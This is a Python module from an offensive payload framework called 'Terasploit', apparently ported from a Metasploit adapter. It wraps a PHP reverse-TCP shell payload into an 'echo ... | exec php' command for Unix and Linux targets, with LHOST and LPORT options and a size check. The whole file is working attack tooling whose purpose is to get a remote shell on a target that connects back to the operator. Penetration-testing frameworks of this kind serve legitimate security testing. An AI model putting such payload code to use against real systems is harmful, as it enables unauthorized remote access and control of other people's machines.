import shlex
from collections.abc import Sequence

from extension.payload.php.base import PHPPayload
from libs.arch import ARCH_CMD
from libs.platform import (
    PLATFORM_LINUX,
    PLATFORM_UNIX,
)
from terasploit.module.payload import (
    ADAPTER,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload, PHPPayload):
    """Cmd/unix adapter that executes a PHP payload via echo | php."""

    NAME: str = "PHP Exec (cmd/unix)"
    DESCRIPTION: str = "Execute a PHP payload as an OS command from a Posix-compatible shell."
    AUTHOR: Sequence = ["Spencer McIntyre", "msutovsky-r7", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/payloads/adapters/cmd/unix/php.rb"],
    ]
    PAYLOAD_TYPE: str = ADAPTER
    HANDLER: object = PayloadHandler.ReverseTCP
    WRAPPED_PAYLOAD_PATH = "modules.payload.singles.php.shell_reverse_tcp"
    ARCH: Sequence = [ARCH_CMD]
    PLATFORM: Sequence = [PLATFORM_UNIX, PLATFORM_LINUX]
    OPTIONS: Sequence = ["LHOST", "LPORT", "BADCHARS"]

    def compatible(self, cached_size: int) -> bool:
        """Return False if the wrapped payload exceeds the echo size limit."""
        return not cached_size >= 120_000

    def generate(self, ctx) -> bytes:
        """Generate the wrapped PHP payload as an echo | php shell command."""
        php_source = self.get_wrapped_payload(ctx).generate(ctx)
        if not self.compatible(len(php_source)):
            raise ValueError(f"Wrapped payload is {len(php_source)} bytes - exceeds the 120,000-byte limit.")
        if "\n" in php_source:
            php_source = self.create_exec_stub(php_source)

        return f"echo {shlex.quote(php_source)} | exec php".encode()
